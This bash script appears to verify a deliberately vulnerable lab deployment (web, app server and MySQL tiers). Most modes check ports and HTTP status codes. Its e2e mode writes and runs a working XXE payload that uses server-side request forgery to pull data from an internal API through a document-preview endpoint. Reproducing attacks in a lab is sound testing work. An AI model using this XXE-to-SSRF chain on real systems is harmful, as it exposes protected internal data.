#!/usr/bin/env bash
# =============================================================================
# verify-tiers.sh — 계층별 통신/동작 검증 (역할별로 해당 인스턴스에서 실행)
#   사용:  bash scripts/verify/verify-tiers.sh <web|was|db|e2e>
#   web : WEB -> WAS 프록시, 정적 UI, 내부 API 403
#   was : WAS 컨텍스트, WAS -> DB TCP 도달, db.properties 정합
#   db  : mysqld, agency_db 테이블, WasToDb 권한/TLS
#   e2e : attacker 에서 WEB(:8081) 경유 XXE->SSRF->A01 in-band 유출 재현
# =============================================================================
. "$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)/common.sh"
load_env
MODE="${1:-}"; [ -n "$MODE" ] || die "모드 필요: web|was|db|e2e"
hr() { printf -- '---- %s ----\n' "$*"; }
code() { curl -s -o /dev/null -w '%{http_code}' --max-time 8 "$@" 2>/dev/null || echo ERR; }

case "$MODE" in
  web)
    hr "WEB: 정적 UI (200 기대)"
    for u in login.html upload.html documents.html; do echo "  /$u -> $(code http://127.0.0.1:${WEB_8081_PORT}/$u)"; done
    hr "WEB: /a01-vuln/documents (401 기대, WAS 프록시 도달)"; echo "  -> $(code http://127.0.0.1:${WEB_8081_PORT}/a01-vuln/documents)"
    hr "WEB: /a01-vuln/internal (403 기대, WEB tier 차단)"; echo "  -> $(code "http://127.0.0.1:${WEB_8081_PORT}/a01-vuln/internal/project?project_id=1")"
    hr "WEB -> WAS:${WAS_HTTP_PORT} TCP 도달"; (timeout 4 bash -c "echo > /dev/tcp/${WAS_PRIVATE_IP}/${WAS_HTTP_PORT}" && echo "  OK") || echo "  FAIL"
    ;;
  was)
    hr "WAS: 컨텍스트 (401 기대: 서블릿 도달)"
    for c in app a01-vuln a01-upload; do echo "  /$c/login -> $(code http://127.0.0.1:${WAS_HTTP_PORT:-8080}/$c/login)"; done
    hr "WAS -> DB:${DB_PORT} TCP 도달"; (timeout 4 bash -c "echo > /dev/tcp/${DB_HOST}/${DB_PORT}" && echo "  OK") || echo "  FAIL"
    hr "db.properties 정합 (비밀번호 미출력)"
    sudo awk -F= 'BEGIN{IGNORECASE=1}/password/{print $1"=***"; next}1' "${DB_PROPERTIES_PATH:-/etc/tomcat/diaglab-db.properties}" 2>/dev/null || echo "  (읽기 권한 필요: sudo)"
    ;;
  db)
    hr "DB: 서비스"; systemctl is-active mysqld 2>/dev/null || systemctl is-active mysql 2>/dev/null || echo "  (미기동)"
    hr "DB: agency_db 테이블"
    sudo mysql -u root -N -e "SHOW TABLES FROM ${DB_NAME};" 2>/dev/null || echo "  (root 접속/권한 확인)"
    hr "DB: ${APP_DB_USER} 권한 (최소권한 확인)"
    sudo mysql -u root -e "SHOW GRANTS FOR '${APP_DB_USER}'@'${APP_DB_ALLOWED_HOST}';" 2>/dev/null || true
    ;;
  e2e)
    : "${LAB_TEST_USER:?}" "${LAB_TEST_PASSWORD:?}"
    WEB="http://${WEB_PRIVATE_IP}:${WEB_8081_PORT}"
    WD="$(mktemp -d)"; CJ="$WD/cookies"
    cat > "$WD/xxe.xml" <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE report [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:${WAS_HTTP_PORT}/a01-vuln/internal/project?project_id=1">
]>
<report><title>Audit</title><content>&xxe;</content></report>
EOF
    hr "E2E-1 내부 API 외부 직접 접근 (403 기대)"; echo "  -> $(code "$WEB/a01-vuln/internal/project?project_id=1")"
    hr "E2E-2 로그인(Set-Cookie)"
    curl -s -i -c "$CJ" --data "username=${LAB_TEST_USER}&password=${LAB_TEST_PASSWORD}" "$WEB/a01-vuln/login" | grep -iE '^HTTP/|LOGIN_OK|^set-cookie:'
    hr "E2E-3 악성 업로드 (201/200, doc_id)"
    R=$(curl -s -b "$CJ" -F 'project_id=1' -F "file=@$WD/xxe.xml;type=text/xml" "$WEB/a01-vuln/upload"); echo "  $R" | tr '\n' ' '; echo
    DOC=$(echo "$R" | awk -F= '/doc_id/{print $2}')
    hr "E2E-4 미리보기 in-band 유출 (project_code/name 반사 기대)"
    curl -s -b "$CJ" -H 'X-Document-Preview: 1' --data "doc_id=$DOC" -w "\n  [HTTP %{http_code}]\n" "$WEB/a01-vuln/preview"
    rm -rf "$WD"
    ;;
  *) die "모드: web|was|db|e2e" ;;
esac
